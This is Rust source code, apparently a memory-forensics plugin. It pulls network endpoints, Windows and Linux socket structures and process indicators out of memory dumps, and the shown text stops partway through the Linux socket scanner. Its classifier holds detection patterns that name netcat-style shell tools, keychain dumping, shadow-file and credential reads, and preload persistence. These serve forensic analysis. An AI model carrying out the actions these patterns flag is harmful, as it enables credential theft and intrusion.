use serde::Deserialize;
use serde_json::{Value, json};
use std::{
    collections::HashSet,
    fs::File,
    io::{self, BufRead, Read, Seek, SeekFrom, Write},
    path::{Path, PathBuf},
    sync::{
        Arc,
        atomic::{AtomicBool, Ordering},
        mpsc,
    },
    thread,
};

const CHUNK_SIZE: usize = 16 * 1024 * 1024;
const OVERLAP: usize = 4096;
const MAX_NETWORK: usize = 250;
const MAX_SOCKETS: usize = 400;
const MAX_INDICATORS: usize = 500;

#[derive(Deserialize)]
#[serde(tag = "type", rename_all = "lowercase")]
enum Command {
    Start {
        protocol: String,
        #[serde(rename = "run_id")]
        _run_id: String,
    },
    Input {
        input_id: String,
        staged_path: PathBuf,
        #[serde(default)]
        metadata: Value,
    },
    Cancel,
    Finish,
}

fn commands(tx: mpsc::SyncSender<(Option<Command>, Arc<AtomicBool>)>) -> io::Result<()> {
    let mut stdin = io::stdin().lock();
    let mut cancelled = Arc::new(AtomicBool::new(false));
    loop {
        let mut line = String::new();
        let n = stdin.by_ref().take(65537).read_line(&mut line)?;
        if n == 0 {
            return Ok(());
        }
        if n > 65536 {
            let _ = tx.send((None, cancelled));
            return Ok(());
        }
        if line.trim().is_empty() {
            continue;
        }
        let command = serde_json::from_str(&line).ok();
        match command {
            Some(Command::Cancel) => cancelled.store(true, Ordering::Relaxed),
            Some(Command::Start { .. }) => cancelled = Arc::new(AtomicBool::new(false)),
            _ => (),
        }
        if tx.send((command, cancelled.clone())).is_err() {
            return Ok(());
        }
    }
}

#[inline]
fn is_all_zero(slice: &[u8]) -> bool {
    let mut chunks = slice.chunks_exact(8);
    for c in &mut chunks {
        if u64::from_ne_bytes(c.try_into().unwrap()) != 0 {
            return false;
        }
    }
    chunks.remainder().iter().all(|&b| b == 0)
}

fn is_printable(b: u8) -> bool {
    (0x20..=0x7e).contains(&b)
}

fn extract_network(raw: &str, lower: &str) -> Option<(&'static str, String)> {
    for (prefix, proto) in [
        ("rdp://", "RDP"),
        ("vnc://", "VNC"),
        ("ssh://", "SSH"),
        ("sftp://", "SFTP"),
        ("smb://", "SMB"),
        ("ftp://", "FTP"),
        ("wss://", "WSS"),
        ("ws://", "WS"),
        ("https://", "HTTPS"),
        ("http://", "HTTP"),
        ("termsrv/", "RDP"),
    ] {
        if let Some(pos) = lower.find(prefix) {
            let tail = &raw[pos..];
            let end = tail
                .find(|c: char| c.is_whitespace() || matches!(c, '"' | '\'' | '<' | '>' | ')' | ']'))
                .unwrap_or(tail.len());
            let token = &tail[..end];
            let host = &token[prefix.len()..];
            if host.len() >= 4
                && !host.starts_with("schemas.microsoft.com")
                && !host.starts_with("www.w3.org")
                && !host.starts_with("crl.microsoft.com")
                && !host.starts_with("www.microsoft.com/pki")
                && !host.starts_with("ocsp.digicert.com")
                && !host.starts_with("ns.adobe.com")
                && !host.starts_with("purl.org")
                && !host.starts_with("www.gnu.org")
                && !host.starts_with("gnu.org")
                && !host.starts_with("bugs.")
                && !host.starts_with("spdx.org")
            {
                return Some((proto, token.chars().take(180).collect()));
            }
        }
    }
    if let Some(pos) = lower.find("full address:s:") {
        let host = raw[pos + "full address:s:".len()..]
            .split_whitespace()
            .next()
            .unwrap_or("");
        if host.len() >= 4 {
            return Some(("RDP", host.chars().take(128).collect()));
        }
    }
    for env_key in ["ssh_connection=", "ssh_client="] {
        if let Some(pos) = lower.find(env_key) {
            let val = raw[pos + env_key.len()..].trim();
            if val.len() >= 7 && val.as_bytes()[0].is_ascii_digit() {
                return Some(("SSH", val.chars().take(128).collect()));
            }
        }
    }
    // Extract IPv4:port endpoints (e.g. `192.168.1.50:4444`, `10.0.0.5:22`)
    if let Some(ep) = extract_ipv4_port(raw) {
        return Some(("IPv4", ep));
    }
    // Extract bracketed IPv6:port (`[2001:db8::1]:8443`) or standalone IPv6 addresses
    if let Some(ep) = extract_ipv6_endpoint(raw) {
        return Some(("IPv6", ep));
    }
    None
}

fn extract_ipv4_port(raw: &str) -> Option<String> {
    let bytes = raw.as_bytes();
    let mut i = 0usize;
    while i < bytes.len() {
        if bytes[i].is_ascii_digit() && (i == 0 || !bytes[i - 1].is_ascii_alphanumeric() && bytes[i - 1] != b'.') {
            let start = i;
            let mut end = i;
            while end < bytes.len() && (bytes[end].is_ascii_digit() || matches!(bytes[end], b'.' | b':')) {
                end += 1;
            }
            let cand = &raw[start..end];
            if let Some((ip_s, port_s)) = cand.split_once(':')
                && !port_s.is_empty()
                && port_s.len() <= 5
                && let Ok(port) = port_s.parse::<u16>()
                && port > 0
                && let Ok(ip) = ip_s.parse::<std::net::Ipv4Addr>()
                && !ip.is_unspecified()
                && !ip.is_broadcast()
                && ip.octets()[0] != 0
            {
                return Some(format!("{ip}:{port}"));
            }
            i = end;
        } else {
            i += 1;
        }
    }
    None
}

fn extract_ipv6_endpoint(raw: &str) -> Option<String> {
    // 1. Bracketed `[ipv6]:port`
    if let Some(l) = raw.find('[')
        && let Some(rel_r) = raw[l + 1..].find(']')
    {
        let r = l + 1 + rel_r;
        let inner = &raw[l + 1..r];
        if inner.contains(':')
            && let Ok(ip) = inner.parse::<std::net::Ipv6Addr>()
            && !ip.is_unspecified()
        {
            if let Some(after) = raw.get(r + 1..).and_then(|s| s.strip_prefix(':')) {
                let pend = after
                    .find(|c: char| !c.is_ascii_digit())
                    .unwrap_or(after.len());
                if pend > 0
                    && let Ok(port) = after[..pend].parse::<u16>()
                    && port > 0
                {
                    return Some(format!("[{ip}]:{port}"));
                }
            }
            if !ip.is_loopback() {
                return Some(ip.to_string());
            }
        }
    }
    // 2. Bare IPv6 token with >= 2 colons and at least 3 hex groups (avoids MAC/time/OID noise)
    for token in raw.split(|c: char| c.is_whitespace() || matches!(c, '"' | '\'' | '<' | '>' | '(' | ')' | ',' | ';')) {
        let cleaned = token.trim_matches(|c: char| matches!(c, '[' | ']' | '.'));
        if cleaned.len() >= 9
            && cleaned.len() <= 45
            && cleaned.bytes().filter(|&b| b == b':').count() >= 2
            && cleaned.bytes().all(|b| b.is_ascii_hexdigit() || b == b':')
            && let Ok(ip) = cleaned.parse::<std::net::Ipv6Addr>()
            && !ip.is_unspecified()
            && !ip.is_loopback()
            && ip.segments().iter().filter(|&&s| s != 0).count() >= 2
        {
            return Some(ip.to_string());
        }
    }
    None
}

fn classify(
    raw: &str,
    offset: u64,
    encoding: &'static str,
    seen_net: &mut HashSet<String>,
    net: &mut Vec<(&'static str, Value)>,
    seen_ind: &mut HashSet<String>,
    ind: &mut Vec<(&'static str, Value)>,
) {
    let trimmed = raw.trim();
    if trimmed.len() < 8 {
        return;
    }
    let lower = trimmed.to_ascii_lowercase();
    if net.len() < MAX_NETWORK
        && let Some((proto, remote)) = extract_network(trimmed, &lower)
    {
        if seen_net.insert(format!("{proto}:{remote}")) {
            net.push(("memory.network", json!({
                "protocol": proto,
                "local_address": "",
                "remote_address": remote,
                "state": "memory-string",
                "offset": format!("{offset:#x}"),
                "encoding": encoding,
            })));
        }
        // Only short-circuit if the string is a bare URL/endpoint; allow shell history
        // or commands containing URLs (e.g. `curl http://...`) to also emit indicators!
        if !trimmed.starts_with(": ") && !lower.starts_with("curl ") && !lower.starts_with("wget ") {
            return;
        }
    }
    if ind.len() >= MAX_INDICATORS {
        return;
    }
    let category = if lower.contains("termsrv/")
        || lower.contains("mstsc")
        || lower.contains("rdpclip")
        || lower.contains("full address:s:")
        || lower.contains("username:s:")
        || lower.contains("tightvnc")
        || lower.contains("realvnc")
        || lower.contains("anydesk")
        || lower.contains("teamviewer")
        || lower.contains(".rdp")
    {
        Some("remote-desktop")
    } else if trimmed.starts_with(r"\\")
        && trimmed.len() > 6
        && !trimmed.starts_with(r"\\?\")
        && trimmed[2..].contains('\\')
        && !trimmed.contains("GlobalRoot")
        && !trimmed.contains("PIPE\\")
    {
        Some("unc-path")
    } else if (lower.contains(r":\users\")
        || lower.contains(r"\desktop\")
        || lower.contains(r"\documents\")
        || lower.contains(r"\downloads\"))
        && !lower.contains("public\\")
        && !lower.contains("default\\")
    {
        Some("user-path")
    } else if (trimmed.starts_with("/home/")
        || trimmed.starts_with("/root/")
        || trimmed.starts_with("/var/www/")
        || trimmed.starts_with("/etc/shadow")
        || trimmed.starts_with("/etc/sudoers")
        || trimmed.starts_with("/Users/")
        || trimmed.starts_with("/Library/LaunchDaemons/")
        || trimmed.starts_with("/Library/LaunchAgents/")
        || trimmed.starts_with("/Applications/"))
        && trimmed.len() <= 200
    {
        Some("unix-path")
    } else if trimmed.len() <= 180
        && trimmed.contains(":x:")
        && (trimmed.ends_with("/bin/bash")
            || trimmed.ends_with("/bin/sh")
            || trimmed.ends_with("/bin/zsh")
            || trimmed.ends_with("/bin/ash")
            || trimmed.ends_with("/bin/fish"))
        && trimmed.split(':').count() == 7
    {
        Some("unix-account")
    } else if trimmed.len() <= 200
        && (trimmed.contains(":$6$")
            || trimmed.contains(":$y$")
            || trimmed.contains(":$5$")
            || trimmed.contains(":$2b$")
            || trimmed.contains(":$2a$"))
        && trimmed.split(':').count() >= 3
        && !trimmed.contains("%s")
    {
        Some("unix-shadow-hash")
    } else if (trimmed.contains("CRON[")
        || trimmed.contains("sshd[")
        || trimmed.contains("Accepted publickey for ")
        || trimmed.contains("Accepted password for ")
        || trimmed.contains("Failed password for ")
        || trimmed.contains("sudo: ")
        || trimmed.contains("pam_unix("))
        && !trimmed.contains("%s")
        && trimmed.len() <= 220
    {
        Some("unix-auth-or-cron")
    } else if trimmed.len() <= 240
        && trimmed.starts_with(": ")
        && trimmed.len() >= 18
        && trimmed.as_bytes()[2..12].iter().all(u8::is_ascii_digit)
        && trimmed.as_bytes()[12] == b':'
        && let Some(semi) = trimmed[13..trimmed.len().min(22)].find(';')
        && trimmed[13 + semi + 1..].trim().len() >= 2
    {
        // Zsh EXTENDED_HISTORY format (`: <unix_ts>:<duration>;<command>` — default on macOS & Kali)
        Some("unix-shell-history")
    } else if trimmed.len() == 11
        && trimmed.starts_with('#')
        && matches!(trimmed.as_bytes()[1], b'1' | b'2')
        && trimmed.as_bytes()[1..].iter().all(u8::is_ascii_digit)
    {
        // Bash HISTTIMEFORMAT timestamp marker (`#<10-digit unix_ts>`)
        Some("unix-shell-history")
    } else if (trimmed.starts_with("PATH=/")
        || trimmed.starts_with("HOME=/home/")
        || trimmed.starts_with("HOME=/Users/")
        || trimmed.starts_with("HOME=/root")
        || trimmed.starts_with("SHELL=/bin/")
        || trimmed.starts_with("SHELL=/usr/bin/")
        || trimmed.starts_with("SHELL=/opt/")
        || trimmed.starts_with("PWD=/")
        || ((trimmed.starts_with("USER=") || trimmed.starts_with("LOGNAME="))
            && trimmed.len() <= 40
            && trimmed.split_once('=').is_some_and(|(_, v)| {
                !v.is_empty()
                    && v.bytes()
                        .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'_' | b'-' | b'.'))
            })))
        && !trimmed.contains("%s")
        && trimmed.len() <= 220
    {
        Some("unix-environ")
    } else if (trimmed.contains("memfd:")
        || (trimmed.starts_with('/') && trimmed.ends_with(" (deleted)")))
        && !trimmed.contains("%s")
        && trimmed.len() <= 200
    {
        Some("linux-fileless-exec")
    } else if (trimmed.starts_with("Kernel command line: ")
        || (trimmed.starts_with("DMI: ") && trimmed.len() >= 16))
        && !trimmed.contains("%s")
        && trimmed.len() <= 240
    {
        Some("linux-dmesg")
    } else if (lower.starts_with("aws_access_key_id=")
        || lower.starts_with("aws_secret_access_key=")
        || lower.starts_with("github_token=")
        || lower.starts_with("api_key=")
        || lower.starts_with("secret_key=")
        || lower.starts_with("password=")
        || lower.starts_with("passwd=")
        || lower.starts_with("sudo_command=")
        || lower.starts_with("sudo_user=")
        || lower.starts_with("dyld_insert_libraries=")
        || lower.starts_with("ld_preload=")
        || lower.starts_with("ld_library_path=")
        || lower.starts_with("histfile=")
        || lower.starts_with("prompt_command=")
        || lower.starts_with("flag=")
        || lower.starts_with("authorization: bearer ")
        || trimmed.starts_with("ssh-rsa AAAA")
        || trimmed.starts_with("ssh-ed25519 AAAA")
        || ((trimmed.contains("BEGIN RSA PRIVATE KEY")
            || trimmed.contains("BEGIN OPENSSH PRIVATE KEY")
            || trimmed.contains("BEGIN EC PRIVATE KEY")
            || trimmed.contains("BEGIN PRIVATE KEY"))
            && !trimmed.contains("%s"))
        || (trimmed.starts_with("eyJ")
            && trimmed.len() >= 36
            && trimmed.matches('.').count() == 2
            && trimmed.bytes().all(|b| b.is_ascii_alphanumeric() || matches!(b, b'-' | b'_' | b'.'))))
        && !trimmed.contains("%s")
        && trimmed.len() <= 240
    {
        Some("credential-or-secret")
    } else if (lower.contains(".exe ")
        || lower.contains("powershell")
        || lower.contains("cmd.exe")
        || lower.starts_with("curl ")
        || lower.starts_with("wget ")
        || lower.starts_with("bash -")
        || lower.starts_with("sh -c ")
        || lower.starts_with("zsh -c ")
        || lower.starts_with("python3 -c ")
        || lower.starts_with("sudo ")
        || lower.starts_with("chmod +x ")
        || lower.starts_with("nc ")
        || lower.starts_with("ncat ")
        || lower.starts_with("socat ")
        || lower.starts_with("ssh ")
        || lower.starts_with("scp ")
        || lower.starts_with("sftp ")
        || lower.starts_with("rsync ")
        || lower.starts_with("iptables ")
        || lower.starts_with("systemctl ")
        || lower.starts_with("crontab ")
        || lower.starts_with("useradd ")
        || lower.starts_with("usermod ")
        || lower.starts_with("tcpdump ")
        || lower.starts_with("nmap ")
        || lower.starts_with("openssl ")
        || lower.starts_with("base64 ")
        || lower.starts_with("git clone ")
        || lower.starts_with("cat /etc/")
        || lower.starts_with("launchctl ")
        || lower.starts_with("osascript ")
        || lower.starts_with("dscl ")
        || lower.starts_with("security find-")
        || lower.starts_with("security dump-keychain")
        || trimmed.contains("<key>ProgramArguments</key>")
        || trimmed.contains("<key>RunAtLoad</key>"))
        && !trimmed.contains("%s")
        && trimmed.len() <= 200
    {
        Some("command-line")
    } else {
        None
    };
    if let Some(kind) = category {
        let clean: String = trimmed.chars().take(200).collect();
        if seen_ind.insert(format!("{kind}:{}", clean.to_ascii_lowercase())) {
            ind.push(("memory.process_indicator", json!({
                "kind": kind,
                "value": clean,
                "encoding": encoding,
                "offset": format!("{offset:#x}"),
                "offset_bytes": offset,
            })));
        }
    }
}

fn le16(b: &[u8], off: usize) -> u16 {
    u16::from_le_bytes([b[off], b[off + 1]])
}

fn le32(b: &[u8], off: usize) -> u32 {
    u32::from_le_bytes(b[off..off + 4].try_into().unwrap())
}

fn le64(b: &[u8], off: usize) -> u64 {
    u64::from_le_bytes(b[off..off + 8].try_into().unwrap())
}

fn be16(b: &[u8], off: usize) -> u16 {
    u16::from_be_bytes([b[off], b[off + 1]])
}

fn read_phys_u64(file: &mut File, size: u64, phys: u64) -> Option<u64> {
    if phys.checked_add(8)? > size {
        return None;
    }
    let mut b = [0u8; 8];
    file.seek(SeekFrom::Start(phys)).ok()?;
    file.read_exact(&mut b).ok()?;
    Some(u64::from_le_bytes(b))
}

fn read_phys_bytes(file: &mut File, size: u64, phys: u64, len: usize) -> Option<Vec<u8>> {
    if phys.checked_add(len as u64)? > size {
        return None;
    }
    let mut b = vec![0u8; len];
    file.seek(SeekFrom::Start(phys)).ok()?;
    file.read_exact(&mut b).ok()?;
    Some(b)
}

fn vtop_x64(file: &mut File, size: u64, dtb: u64, va: u64) -> Option<u64> {
    let pml4 = dtb & 0x000f_ffff_ffff_f000;
    let e1 = read_phys_u64(file, size, pml4 + ((va >> 39) & 0x1ff) * 8)?;
    if e1 & 1 == 0 {
        return None;
    }
    let e2 = read_phys_u64(file, size, (e1 & 0x000f_ffff_ffff_f000) + ((va >> 30) & 0x1ff) * 8)?;
    if e2 & 1 == 0 {
        return None;
    }
    if e2 & 0x80 != 0 {
        return Some((e2 & 0x000f_ffff_c000_0000) | (va & 0x3fff_ffff));
    }
    let e3 = read_phys_u64(file, size, (e2 & 0x000f_ffff_ffff_f000) + ((va >> 21) & 0x1ff) * 8)?;
    if e3 & 1 == 0 {
        return None;
    }
    if e3 & 0x80 != 0 {
        return Some((e3 & 0x000f_ffff_ffe0_0000) | (va & 0x1f_ffff));
    }
    let e4 = read_phys_u64(file, size, (e3 & 0x000f_ffff_ffff_f000) + ((va >> 12) & 0x1ff) * 8)?;
    if e4 & 1 == 0 {
        return None;
    }
    Some((e4 & 0x000f_ffff_ffff_f000) | (va & 0xfff))
}

fn format_ip(bytes: &[u8], is_v6: bool) -> String {
    if is_v6 && bytes.len() >= 16 {
        let arr: [u8; 16] = bytes[..16].try_into().unwrap();
        std::net::Ipv6Addr::from(arr).to_string()
    } else if bytes.len() >= 4 {
        std::net::Ipv4Addr::new(bytes[0], bytes[1], bytes[2], bytes[3]).to_string()
    } else {
        String::new()
    }
}

fn filetime_to_iso(ft: u64) -> String {
    const EPOCH_DIFF_100NS: u64 = 116_444_736_000_000_000;
    if !(127_000_000_000_000_000..=150_000_000_000_000_000).contains(&ft) {
        return String::new();
    }
    let secs = (ft - EPOCH_DIFF_100NS) / 10_000_000;
    format!("unix:{secs}")
}

fn tcp_state_name(state: u32) -> Option<&'static str> {
    Some(match state {
        0 => "CLOSED",
        1 => "LISTENING",
        2 => "SYN_SENT",
        3 => "SYN_RCVD",
        4 => "ESTABLISHED",
        5 => "FIN_WAIT1",
        6 => "FIN_WAIT2",
        7 => "CLOSE_WAIT",
        8 => "CLOSING",
        9 => "LAST_ACK",
        12 => "TIME_WAIT",
        13 => "DELETE_TCB",
        _ => return None,
    })
}

fn read_owner_eprocess(file: &mut File, size: u64, dtb: u64, ep_va: u64) -> Option<(u32, String)> {
    if !(0xffff_8000_0000_0000..=0xffff_ffff_ffff_f000).contains(&ep_va) {
        return None;
    }
    let phys = vtop_x64(file, size, dtb, ep_va)?;
    let raw = read_phys_bytes(file, size, phys, 0x5c0)?;
    for &(pid_off, name_off) in &[
        (0x440usize, 0x5a8usize), // Win10 19041 / Win11 22621
        (0x1d0, 0x338),           // Win11 26100
        (0x2e8, 0x450),           // Win10 18362/14393
        (0x2e0, 0x450),           // Win10 17134
        (0x180, 0x2e0),           // Win7 SP1 x64
    ] {
        let name_bytes = &raw[name_off..name_off + 15];
        let end = name_bytes.iter().position(|&b| b == 0).unwrap_or(15);
        if !(3..=15).contains(&end) || !name_bytes[0].is_ascii_alphabetic() {
            continue;
        }
        if !name_bytes[..end]
            .iter()
            .all(|&b| b.is_ascii_alphanumeric() || matches!(b, b'.' | b'_' | b'-' | b' '))
        {
            continue;
        }
        let s = std::str::from_utf8(&name_bytes[..end]).ok()?;
        let low = s.to_ascii_lowercase();
        if low == "system" || low.ends_with(".exe") || low.ends_with(".ex") {
            let pid = le64(&raw, pid_off) as u32;
            if pid <= 1_000_000 {
                return Some((pid, s.to_owned()));
            }
        }
    }
    None
}

fn resolve_windows_sockets(
    file: &mut File,
    size: u64,
    dtb: u64,
    tcpe_offsets: &[u64],
    tcpl_offsets: &[u64],
    udpa_offsets: &[u64],
) -> Vec<(&'static str, Value)> {
    let mut out = Vec::new();
    let mut seen: HashSet<String> = HashSet::new();

    // 1. TcpE (_TCP_ENDPOINT)
    for &ep_phys in tcpe_offsets {
        if out.len() >= MAX_SOCKETS {
            break;
        }
        let Some(ep) = read_phys_bytes(file, size, ep_phys, 0x310) else {
            continue;
        };
        let state_raw = le32(&ep, 0x6c);
        let Some(state) = tcp_state_name(state_raw) else {
            continue;
        };
        let lport = be16(&ep, 0x70);
        let rport = be16(&ep, 0x72);
        if lport == 0 && rport == 0 {
            continue;
        }
        // Determine address family via InetAF (+0x10 or +0x18 -> +0x18 AF_INET=2 / AF_INET6=23)
        let mut is_v6 = false;
        let mut af_ok = false;
        let mut addrinfo_va = 0u64;
        for &(af_off, ai_off) in &[(0x10usize, 0x18usize), (0x18, 0x20)] {
            let af_ptr = le64(&ep, af_off);
            let ai_ptr = le64(&ep, ai_off);
            if af_ptr >= 0xffff_8000_0000_0000
                && ai_ptr >= 0xffff_8000_0000_0000
                && let Some(af_phys) = vtop_x64(file, size, dtb, af_ptr)
                && let Some(af_bytes) = read_phys_bytes(file, size, af_phys + 0x18, 2)
            {
                let af = u16::from_le_bytes([af_bytes[0], af_bytes[1]]);
                if af == 2 || af == 23 {
                    is_v6 = af == 23;
                    af_ok = true;
                    addrinfo_va = ai_ptr;
                    break;
                }
            }
        }
        if !af_ok {
            continue;
        }
        let mut local_ip = if is_v6 { "::".to_owned() } else { "0.0.0.0".to_owned() };
        let mut remote_ip = if is_v6 { "::".to_owned() } else { "0.0.0.0".to_owned() };
        if let Some(ai_phys) = vtop_x64(file, size, dtb, addrinfo_va)
            && let Some(ai) = read_phys_bytes(file, size, ai_phys, 0x20)
        {
            let loc_va = le64(&ai, 0x00);
            let rem_va = le64(&ai, 0x10);
            if rem_va >= 0xffff_8000_0000_0000
                && let Some(rp) = vtop_x64(file, size, dtb, rem_va)
                && let Some(rb) = read_phys_bytes(file, size, rp, 16)
            {
                remote_ip = format_ip(&rb, is_v6);
            }
            if loc_va >= 0xffff_8000_0000_0000
                && let Some(lp1) = vtop_x64(file, size, dtb, loc_va)
                && let Some(lptr1) = read_phys_u64(file, size, lp1 + 0x10)
                && lptr1 >= 0xffff_8000_0000_0000
                && let Some(lp2) = vtop_x64(file, size, dtb, lptr1)
            {
                // Win10 _LOCAL_ADDRESS: pData (+0x10) points to struct whose +0x00 is pointer to in_addr.
                if let Some(lptr2) = read_phys_u64(file, size, lp2)
                    && lptr2 >= 0xffff_8000_0000_0000
                    && let Some(lp3) = vtop_x64(file, size, dtb, lptr2)
                    && let Some(lb) = read_phys_bytes(file, size, lp3, 16)
                {
                    local_ip = format_ip(&lb, is_v6);
                } else if let Some(lb) = read_phys_bytes(file, size, lp2, 16) {
                    local_ip = format_ip(&lb, is_v6);
                }
            }
        }
        let mut owner_pid = 0u32;
        let mut owner_name = String::new();
        for &oo in &[0x2d8usize, 0x270, 0x268, 0x258, 0x248, 0x238, 0x2b8, 0x2e0] {
            if oo + 8 <= ep.len()
                && let Some((pid, nm)) = read_owner_eprocess(file, size, dtb, le64(&ep, oo))
            {
                owner_pid = pid;
                owner_name = nm;
                break;
            }
        }
        let mut created = String::new();
        for &co in &[0x2e8usize, 0x280, 0x278, 0x268, 0x258, 0x248] {
            if co + 8 <= ep.len() {
                let c = filetime_to_iso(le64(&ep, co));
                if !c.is_empty() {
                    created = c;
                    break;
                }
            }
        }
        let proto = if is_v6 { "TCPv6" } else { "TCPv4" };
        let key = format!("{proto}:{local_ip}:{lport}->{remote_ip}:{rport}:{state}:{owner_pid}");
        if seen.insert(key) {
            out.push(("memory.network", json!({
                "protocol": proto,
                "local_address": local_ip,
                "local_port": lport,
                "remote_address": remote_ip,
                "remote_port": rport,
                "state": state,
                "pid": owner_pid,
                "process_name": owner_name,
                "created": created,
                "offset": format!("{ep_phys:#x}"),
                "backend": "native-netscan",
            })));
        }
    }

    // 2. TcpL (_TCP_LISTENER)
    for &ep_phys in tcpl_offsets {
        if out.len() >= MAX_SOCKETS {
            break;
        }
        let Some(ep) = read_phys_bytes(file, size, ep_phys, 0x100) else {
            continue;
        };
        let port = be16(&ep, 0x72);
        if port == 0 {
            continue;
        }
        let mut is_v6 = false;
        let mut af_ok = false;
        for &ao in &[0x28usize, 0x20, 0x30] {
            let ptr = le64(&ep, ao);
            if ptr >= 0xffff_8000_0000_0000
                && let Some(p) = vtop_x64(file, size, dtb, ptr)
                && let Some(b) = read_phys_bytes(file, size, p + 0x18, 2)
            {
                let af = u16::from_le_bytes([b[0], b[1]]);
                if af == 2 || af == 23 {
                    is_v6 = af == 23;
                    af_ok = true;
                    break;
                }
            }
        }
        if !af_ok {
            continue;
        }
        let mut owner_pid = 0u32;
        let mut owner_name = String::new();
        for &oo in &[0x30usize, 0x28, 0x38] {
            if let Some((pid, nm)) = read_owner_eprocess(file, size, dtb, le64(&ep, oo)) {
                owner_pid = pid;
                owner_name = nm;
                break;
            }
        }
        let created = filetime_to_iso(le64(&ep, 0x40));
        let proto = if is_v6 { "TCPv6" } else { "TCPv4" };
        let local_ip = if is_v6 { "::" } else { "0.0.0.0" };
        let key = format!("{proto}:{local_ip}:{port}:LISTENING:{owner_pid}");
        if seen.insert(key) {
            out.push(("memory.network", json!({
                "protocol": proto,
                "local_address": local_ip,
                "local_port": port,
                "remote_address": if is_v6 { "::" } else { "0.0.0.0" },
                "remote_port": 0,
                "state": "LISTENING",
                "pid": owner_pid,
                "process_name": owner_name,
                "created": created,
                "offset": format!("{ep_phys:#x}"),
                "backend": "native-netscan",
            })));
        }
    }

    // 3. UdpA (_UDP_ENDPOINT)
    for &ep_phys in udpa_offsets {
        if out.len() >= MAX_SOCKETS {
            break;
        }
        let Some(ep) = read_phys_bytes(file, size, ep_phys, 0x100) else {
            continue;
        };
        let mut owner_pid = 0u32;
        let mut owner_name = String::new();
        for &oo in &[0x28usize, 0x30, 0x20] {
            if let Some((pid, nm)) = read_owner_eprocess(file, size, dtb, le64(&ep, oo)) {
                owner_pid = pid;
                owner_name = nm;
                break;
            }
        }
        if owner_name.is_empty() {
            continue;
        }
        let mut is_v6 = false;
        for &ao in &[0x68usize, 0x20, 0x28] {
            let ptr = le64(&ep, ao);
            if ptr >= 0xffff_8000_0000_0000
                && let Some(p) = vtop_x64(file, size, dtb, ptr)
                && let Some(b) = read_phys_bytes(file, size, p + 0x18, 2)
            {
                let af = u16::from_le_bytes([b[0], b[1]]);
                if af == 2 || af == 23 {
                    is_v6 = af == 23;
                    break;
                }
            }
        }
        let port = be16(&ep, 0x78);
        let created = filetime_to_iso(le64(&ep, 0x58));
        let proto = if is_v6 { "UDPv6" } else { "UDPv4" };
        let local_ip = if is_v6 { "::" } else { "0.0.0.0" };
        let key = format!("{proto}:{local_ip}:{port}:STATELESS:{owner_pid}");
        if seen.insert(key) {
            out.push(("memory.network", json!({
                "protocol": proto,
                "local_address": local_ip,
                "local_port": port,
                "remote_address": "*",
                "remote_port": 0,
                "state": "STATELESS",
                "pid": owner_pid,
                "process_name": owner_name,
                "created": created,
                "offset": format!("{ep_phys:#x}"),
                "backend": "native-netscan",
            })));
        }
    }

    out
}

fn find_tag(haystack: &[u8], tag: &[u8; 4]) -> Option<usize> {
    if haystack.len() < 4 {
        return None;
    }
    let b0 = tag[0];
    let end = haystack.len() - 4;
    for i in 0..=end {
        if haystack[i] == b0
            && haystack[i + 1] == tag[1]
            && haystack[i + 2] == tag[2]
            && haystack[i + 3] == tag[3]
        {
            return Some(i);
        }
    }
    None
}

struct LinuxSockCandidate {
    file_off: u64,
    family: u16,
    state: u8,
    daddr_v4: [u8; 4],
    saddr_v4: [u8; 4],
    daddr_v6: [u8; 16],
    saddr_v6: [u8; 16],
    dport: u16,
    sport: u16,
    prot: u64,
    net: u64,
    type_proto_at_202: Option<(u16, u16)>,
}

fn linux_tcp_state_name(state: u8) -> &'static str {
    match state {
        1 => "ESTABLISHED",
        2 => "SYN_SENT",
        3 => "SYN_RECV",
        4 => "FIN_WAIT1",
        5 => "FIN_WAIT2",
        6 => "TIME_WAIT",
        7 => "CLOSE",
        8 => "CLOSE_WAIT",
        9 => "LAST_ACK",
        10 => "LISTEN",
        11 => "CLOSING",
        _ => "UNKNOWN",
    }
}

fn collect_linux_sock_ranges(file: &mut File, size: u64, head: &[u8]) -> Vec<(u64, u64)> {
    let mut ranges = Vec::new();
    if head.len() >= 32 && (head.starts_with(b"EMiL") || head.starts_with(b"LiME")) {
        let little = head.starts_with(b"EMiL");
        let magic = if little { b"EMiL" } else { b"LiME" };
        let mut off = 0u64;
        let mut lh = [0u8; 32];
        while off + 32 <= size && ranges.len() < 256 {
            if file.seek(SeekFrom::Start(off)).is_err()
                || file.read_exact(&mut lh).is_err()
                || &lh[0..4] != magic
            {
                break;
            }
            let saddr = if little {
                le64(&lh, 8)
            } else {
                u64::from_be_bytes(lh[8..16].try_into().unwrap())
            };
            let eaddr = if little {
                le64(&lh, 16)
            } else {
                u64::from_be_bytes(lh[16..24].try_into().unwrap())
            };
            let Some(rlen) = eaddr.checked_sub(saddr).and_then(|d| d.checked_add(1)) else {
                break;
            };
            if rlen == 0 || off + 32 + rlen > size {
                break;
            }
            ranges.push((off + 32, off + 32 + rlen));
            off += 32 + rlen;
        }
    } else if head.len() >= 64 && head.starts_with(b"\x7fELF") && head[4] == 2 && head[5] == 1 {
        let phoff = le64(head, 32);
        let phentsize = le16(head, 54) as u64;
        let phnum = (le16(head, 56) as u64).min(4096);
        if phoff > 0 && phentsize >= 56 && phoff + phnum * phentsize <= size {
            let mut ph = vec![0u8; phentsize as usize];
            for i in 0..phnum {
                if file.seek(SeekFrom::Start(phoff + i * phentsize)).is_ok()
                    && file.read_exact(&mut ph).is_ok()
                    && le32(&ph, 0) == 1
                {
                    let poff = le64(&ph, 8);
                    let pfilesz = le64(&ph, 32);
                    if pfilesz >= 65536 && poff + pfilesz <= size {
                        ranges.push((poff, poff + pfilesz));
                    }
                }
            }
        }
    }
    if ranges.is_empty() {
        ranges.push((0, size));
    }
    ranges
}

fn scan_linux_sockets(
    path: &Path,
    size: u64,
    head: &[u8],
    cancelled: &AtomicBool,
) -> io::Result<Vec<(&'static str, Value)>> {
    let mut file = File::open(path)?;
    let ranges = collect_linux_sock_ranges(&mut file, size, head);
    let mut buf = vec![0u8; CHUNK_SIZE + OVERLAP];
    let mut cands: Vec<LinuxSockCandidate> = Vec::new();
    let mut prot_counts: std::collections::HashMap<u64, usize> = std::collections::HashMap::new();
    let mut net_counts: std::collections::HashMap<u64, usize> = std::collections::HashMap::new();
    let mut prot_kind_votes: std::collections::HashMap<u64, (usize, usize, usize)> =
        std::collections::HashMap::new(); // prot -> (tcp_votes, udp_votes, raw_votes)

    for (rstart, rend) in ranges {
        let scan_mod = (rstart % 64) as usize;
        let mut off = rstart;
        let mut carry = 0usize;
